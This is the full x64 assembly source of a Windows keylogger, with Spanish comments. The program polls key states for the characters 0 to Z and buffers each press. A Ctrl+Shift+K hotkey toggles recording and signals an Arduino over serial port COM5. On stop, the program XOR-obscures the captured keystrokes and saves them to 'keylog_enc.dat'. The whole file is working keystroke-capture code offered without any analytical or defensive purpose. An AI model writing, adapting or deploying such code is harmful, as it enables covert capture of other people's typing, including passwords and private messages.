; Compilacion:
; uasm64 -win64 main.asm
; GoLink.exe main.obj kernel32.dll user32.dll /fo main.exe /console /entry main

OPTION CASEMAP:NONE

; Prototipos Win32 API
EXTERN GetAsyncKeyState:PROC
EXTERN Sleep:PROC
EXTERN CreateFileA:PROC
EXTERN GetCommState:PROC
EXTERN SetCommState:PROC
EXTERN SetCommTimeouts:PROC
EXTERN WriteFile:PROC
EXTERN ReadFile:PROC
EXTERN CloseHandle:PROC
EXTERN ExitProcess:PROC

; Constantes Win32
GENERIC_READ        EQU 80000000h
GENERIC_WRITE       EQU 40000000h
OPEN_EXISTING       EQU 3
CREATE_ALWAYS       EQU 2
FILE_ATTRIBUTE_NORM EQU 80h
VK_CONTROL          EQU 11h
VK_SHIFT            EQU 10h
VK_K                EQU 4Bh
XOR_KEY             EQU 5Ah         ; Clave XOR simple para el log

; Estructuras para configuracion UART
DCB STRUCT
    DCBlength       DWORD ?
    BaudRate        DWORD ?
    fBits           DWORD ?
    wReserved       WORD  ?
    XonLim          WORD  ?
    XoffLim         WORD  ?
    ByteSize        BYTE  ?
    Parity          BYTE  ?
    StopBits        BYTE  ?
    XonChar         BYTE  ?
    XoffChar        BYTE  ?
    ErrorChar       BYTE  ?
    EofChar         BYTE  ?
    EvtChar         BYTE  ?
    wReserved1      WORD  ?
DCB ENDS

COMMTIMEOUTS STRUCT
    ReadIntervalTimeout         DWORD ?
    ReadTotalTimeoutMultiplier  DWORD ?
    ReadTotalTimeoutConstant    DWORD ?
    WriteTotalTimeoutMultiplier DWORD ?
    WriteTotalTimeoutConstant   DWORD ?
COMMTIMEOUTS ENDS

; Macro para verificar si una tecla acaba de ser presionada 
CHECK_KEY_PRESSED MACRO vkCode
    mov ecx, vkCode
    call GetAsyncKeyState
    test ax, 1
ENDM

; Macro para cifrar un bloque de memoria con XOR
XOR_BUFFER MACRO bufPtr, bufLen, keyVal
    LOCAL xor_loop, xor_done
    xor rcx, rcx
    mov rdx, bufLen
xor_loop:
    cmp rcx, rdx
    jge xor_done
    xor BYTE PTR [bufPtr + rcx], keyVal
    inc rcx
    jmp xor_loop
xor_done:
ENDM

.DATA
    comPortName     BYTE "\\.\COM5", 0
    logFileName     BYTE "keylog_enc.dat", 0
    hSerial         QWORD 0
    hLogFile        QWORD 0
    isRecording     BYTE 0              ; 0 = Detenido, 1 = Grabando
    cmdByte         BYTE 0
    ackByte         BYTE 0
    bytesRW         DWORD 0
    
    keyBuffer       BYTE 4096 DUP(0)    ; Buffer de teclas capturadas
    bufIndex        QWORD 0

    serialDCB       DCB <>
    timeouts        COMMTIMEOUTS <>

.CODE

; Inicializa y configura el puerto serie a 9600 baudios, 8N1

InitSerial PROC
    sub rsp, 48h                        ; Shadow space + parametros en pila

    lea rcx, comPortName
    mov edx, GENERIC_READ OR GENERIC_WRITE
    xor r8d, r8d
    xor r9d, r9d
    mov QWORD PTR [rsp+20h], OPEN_EXISTING
    mov QWORD PTR [rsp+28h], 0
    mov QWORD PTR [rsp+30h], 0
    call CreateFileA
    mov hSerial, rax

    mov serialDCB.DCBlength, SIZEOF DCB
    mov rcx, hSerial
    lea rdx, serialDCB
    call GetCommState

    mov serialDCB.BaudRate, 9600
    mov serialDCB.ByteSize, 8
    mov serialDCB.Parity, 0
    mov serialDCB.StopBits, 0

    mov rcx, hSerial
    lea rdx, serialDCB
    call SetCommState

    mov timeouts.ReadIntervalTimeout, 50
    mov timeouts.ReadTotalTimeoutConstant, 50
    mov timeouts.ReadTotalTimeoutMultiplier, 10
    mov rcx, hSerial
    lea rdx, timeouts
    call SetCommTimeouts

    add rsp, 48h
    ret
InitSerial ENDP

; Envía comando ('1' o '0') al Arduino y espera confirmación ('A')
SendArduinoHandshake PROC
    sub rsp, 38h

    ; Enviar comando
    mov rcx, hSerial
    lea rdx, cmdByte
    mov r8d, 1
    lea r9, bytesRW
    mov QWORD PTR [rsp+20h], 0
    call WriteFile

    ; Leer ACK (Handshake)
    mov rcx, hSerial
    lea rdx, ackByte
    mov r8d, 1
    lea r9, bytesRW
    mov QWORD PTR [rsp+20h], 0
    call ReadFile

    add rsp, 38h
    ret
SendArduinoHandshake ENDP

; Cifra el buffer con XOR y lo guarda en disco
SaveEncryptedLog PROC
    sub rsp, 48h

    cmp bufIndex, 0
    je skip_save

    lea rsi, keyBuffer
    XOR_BUFFER rsi, bufIndex, XOR_KEY

    lea rcx, logFileName
    mov edx, GENERIC_WRITE
    xor r8d, r8d
    xor r9d, r9d
    mov QWORD PTR [rsp+20h], CREATE_ALWAYS
    mov QWORD PTR [rsp+28h], FILE_ATTRIBUTE_NORM
    mov QWORD PTR [rsp+30h], 0
    call CreateFileA
    mov hLogFile, rax

    mov rcx, hLogFile
    lea rdx, keyBuffer
    mov r8, bufIndex
    lea r9, bytesRW
    mov QWORD PTR [rsp+20h], 0
    call WriteFile

    mov rcx, hLogFile
    call CloseHandle

    mov bufIndex, 0                     ; Reinicia indice para la siguiente sesion
skip_save:
    add rsp, 48h
    ret
SaveEncryptedLog ENDP

; Punto de entrada principal
main PROC
    sub rsp, 28h

    call InitSerial
    mov cmdByte, '0'
    call SendArduinoHandshake           ; Estado inicial: Detenido

main_loop:
    ; Combinacion: Ctrl + Shift + K
    mov ecx, VK_CONTROL
    call GetAsyncKeyState
    test ax, 8000h                      ; Bit 15 = tecla actualmente presionada
    jz check_keys

    mov ecx, VK_SHIFT
    call GetAsyncKeyState
    test ax, 8000h
    jz check_keys

    CHECK_KEY_PRESSED VK_K
    jz check_keys

    ; Alternar estado de grabacion
    xor isRecording, 1
    cmp isRecording, 1
    je start_rec

stop_rec:
    mov cmdByte, '0'
    call SendArduinoHandshake
    call SaveEncryptedLog
    jmp loop_delay

start_rec:
    mov cmdByte, '1'
    call SendArduinoHandshake
    jmp loop_delay

check_keys:
    cmp isRecording, 1
    jne loop_delay

    ; Escanear teclas (ASCII '0' a 'Z' -> 30h a 5Ah)
    mov ebx, 30h
scan_loop:
    cmp ebx, 5Ah
    jg loop_delay

    CHECK_KEY_PRESSED ebx
    jz next_key

    ; Guardar tecla en el buffer si hay espacio
    mov rax, bufIndex
    cmp rax, 4095
    jge next_key
    lea rdi, keyBuffer
    mov BYTE PTR [rdi + rax], bl
    inc bufIndex

next_key:
    inc ebx
    jmp scan_loop

loop_delay:
    mov ecx, 20                         ; Sondeo cada 20 ms
    call Sleep
    jmp main_loop

    add rsp, 28h
    xor ecx, ecx
    call ExitProcess
main ENDP

END